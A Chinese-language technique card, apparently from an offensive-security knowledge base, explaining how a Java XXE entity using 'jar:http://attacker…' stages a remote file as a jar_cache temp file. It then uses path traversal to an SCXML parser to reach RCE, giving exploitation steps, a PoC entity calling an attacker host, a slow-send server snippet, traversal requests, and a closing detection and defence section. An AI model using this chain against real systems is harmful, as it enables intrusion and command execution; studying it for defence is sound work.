---
id: web-generic-xxe-java-jar-protocol-remote-file-cache-staging
title: Java XXE 用 jar:http 协议把远程文件落成目标 jar_cache 临时文件：无上传点时的载荷投递与二次解析
type: scenario
domain: web
path: web/generic/xxe
technique: java-xxe-jar-protocol-remote-file-cache-staging
aliases:
- jar 协议上传临时文件
- jar_cache 落盘
- XXE jar:http
- JarURLConnection 临时文件
- 无上传点载荷投递
tags:
- java
- xxe
- jar
- jar-cache
- temp-file
- payload-staging
- file-parse
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V740
  verified_at: '2026-11-14T07:53:45+08:00'
  notes: 已对照原文与截图核对：jar:http 实体触发 JarURLConnection 下载并缓存为 java.io.tmpdir/jar_cache*.tmp、慢速发送 contents[:-1]+sleep30+最后1字节保活、非 jar 格式文件+任意不存在条目均可落盘，均与原文 server.py 及图01（Java/1.8.0_301 请求 le1a.jar）、图02（多个 jar_cache*.tmp）、图03（缓存内容即 SCXML PoC）一致；二次解析走 /object 路径穿越至 jar_cache 与图04 一致。与 netdoc 读卡（读原语）、fastjson jar_cache fd 重载卡（入口 fastjson、后续类加载）、URLClassLoader 上传卡（有上传点）边界成立。未验证点：未复跑；原文打远程阶段仅展示比赛已结束与表情包，未实际在远程完成 netdoc 定位与触发，卡内按本地已验证链+远程方法建议表述，未夸大为远程成功。
---

## 一句话结论

Java 应用存在 XXE 且允许外部实体访问攻击者服务器时，把实体写成 `jar:http://attacker/poc.jar!/任意条目`，JDK 的 JarURLConnection 会把远程“jar”下载并缓存为目标 `java.io.tmpdir` 下的 `jar_cache<随机>.tmp`；攻击者用慢速发送最后一个字节的方式保持连接与缓存文件存活，再引导另一个读文件/解析文件的功能（如路径穿越的 SCXML 解析）加载该临时文件，即可在没有上传点的场景完成载荷投递与 RCE。

## 原理

- **jar: URL 的解析**：Java 的 `jar:` 协议把 `jar:<url>!/<entry>` 中的 `<url>` 当作 jar 文件打开。当 `<url>` 是 `http://` 时，`JarURLConnection` 会先把远程资源完整下载到本地临时文件（`java.io.tmpdir/jar_cache<随机>.tmp`），再从这个本地文件读取条目。
- **临时缓存的可利用性**：缓存文件名随机但位于可列举的临时目录；只要下载连接/流未关闭，缓存文件就存在。原文的攻击服务器先发送 `contents[:-1]`，`sleep(30)` 后再发最后一个字节，使目标端 jar 下载一直处于未完成状态，从而在 30 秒窗口内让 `jar_cache*.tmp` 保持打开与可见（普通完整下载后缓存也可能短暂存在，但慢速法可稳定利用）。
- **内容不受 jar 格式约束**：本技巧不要求文件真是压缩包——实体只需要一个可被下载的字节流；`!/le1a.txt` 指定一个不存在的条目也无妨，下载发生在打开 jar 阶段。因此可以把任意文本（如 SCXML、XML、序列化数据、脚本）伪装成 `.jar` 落盘。
- **二次解析形成 RCE**：载荷落盘后，攻击者需要目标把这个临时文件当代码/配置解析。原文用 SCXML 端点的路径穿越参数 `object=../../../../tmp/jar_cache<随机>.tmp` 指向该文件，`SCXMLReader` 解析其中的 `<assign expr=...>` 触发命令执行（见关联卡）。
- **为什么是“无上传点”的通用投递**：XXE 常见于 XML 解析接口，而很多目标没有文件上传；jar 协议把“读取远程 URL”变成“写入本地临时文件”，把 SSRF/XXE 的读原语升级成写原语，再交给任意文件解析 sink。

## 触发条件

- 目标解析用户可控 XML 且允许外部实体（DOCTYPE/外部实体未被禁用），并能访问攻击者 HTTP 服务。
- JDK 的 `jar` URL 协议可用（默认可用）。
- 存在第二个“按路径读取并解析文件”的 sink（文件包含、XML/SCXML 解析、反序列化、模板加载等），且可通过路径穿越或已知临时目录定位 jar_cache 文件。
- 临时目录路径可预测/可列举（Linux `/tmp`；可通过 `netdoc`/`file` 协议列目录辅助，见 [[web-generic-xxe-java-netdoc-file-directory-listing]]）。

## 利用步骤

1. 准备恶意内容文件（如 SCXML PoC），改名为 `le1a.jar`（无需真是合法 jar），放在攻击者 HTTP 服务器。
2. 启动慢速传输服务器：响应头 `Content-Type: application/java-archive`，发送文件除最后一个字节外的全部内容，`sleep(30)` 后再发最后一个字节。
3. 在目标可访问的位置放置 XXE XML：`<!ENTITY xxe SYSTEM "jar:http://attacker:4444/le1a.jar!/le1a.txt">`，通过目标 XXE 接口加载该 XML。
4. 目标服务器发起下载，临时目录生成 `jar_cache<随机>.tmp`，内容即恶意文件；利用 `netdoc:///tmp/` 或报错回显定位文件名。
5. 用第二个 sink（如 `object=../../../../tmp/jar_cache<随机>.tmp`）解析/执行该临时文件，完成 RCE。

## PoC

```xml
<!-- 攻击者服务器上的 xxe.xml -->
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "jar:http://attacker:4444/le1a.jar!/le1a.txt"> ]>
<root><name>&xxe;</name></root>
```

```python
# 慢速 jar 服务器：发送到倒数第二个字节后等待，保持 jar_cache 存活
contents = open(jar_file, 'rb').read()
self.request.sendall(b'HTTP/1.0 200 OK\r\nContent-Type: application/java-archive\r\n\r\n')
self.request.sendall(contents[:-1])
time.sleep(30)
self.request.sendall(contents[-1:])
```

```text
# 触发 XXE 下载
GET /xxe?uri=http://attacker:7777/xxe.xml
# 定位并二次解析临时文件
GET /object?object=../../../../tmp/jar_cache<随机>.tmp
```

## 变体与关联

- 二次解析为 SCXML 表达式 RCE：[[web-java-expression-scxml-assign-expression-rce-script-bypass]]。
- 同一 jar_cache 机制用于类加载：fastjson 的 `jar:http` 拉取 JAR 后经 `/proc/self/fd/N` 或 `jar:file:` 加载恶意类，见 [[web-java-deser-fastjson-jar-cache-fd-reload-rce]]。
- 临时目录列举：`netdoc:///tmp/` 或 `file:///tmp/`，见 [[web-generic-xxe-java-netdoc-file-directory-listing]]。
- 变体：把载荷换成 XML 配置、序列化数据、模板文件等，交给对应解析 sink；慢速发送也可换成大文件/限速以延长窗口。

## 检测与防御

- 检测：XML 外部实体中出现 `jar:` 协议或指向外部主机的 URL；应用进程对外发起下载并在 `java.io.tmpdir` 生成 `jar_cache*.tmp`；随后有请求以路径穿越方式读取 `/tmp` 或 `java.io.tmpdir` 下文件。
- 修复：禁用 DOCTYPE/外部实体（`disallow-doctype-decl`、`external-general-entities=false`）；限制 XML 解析器的协议处理器，只允许 `file`/白名单协议；给所有文件解析 sink 加根目录限制（禁止 `../`）。
- 加固：临时目录独立且不可被业务读取；监控 `jar_cache` 文件生成与异常下载；对 XXE 与路径穿越做统一过滤。
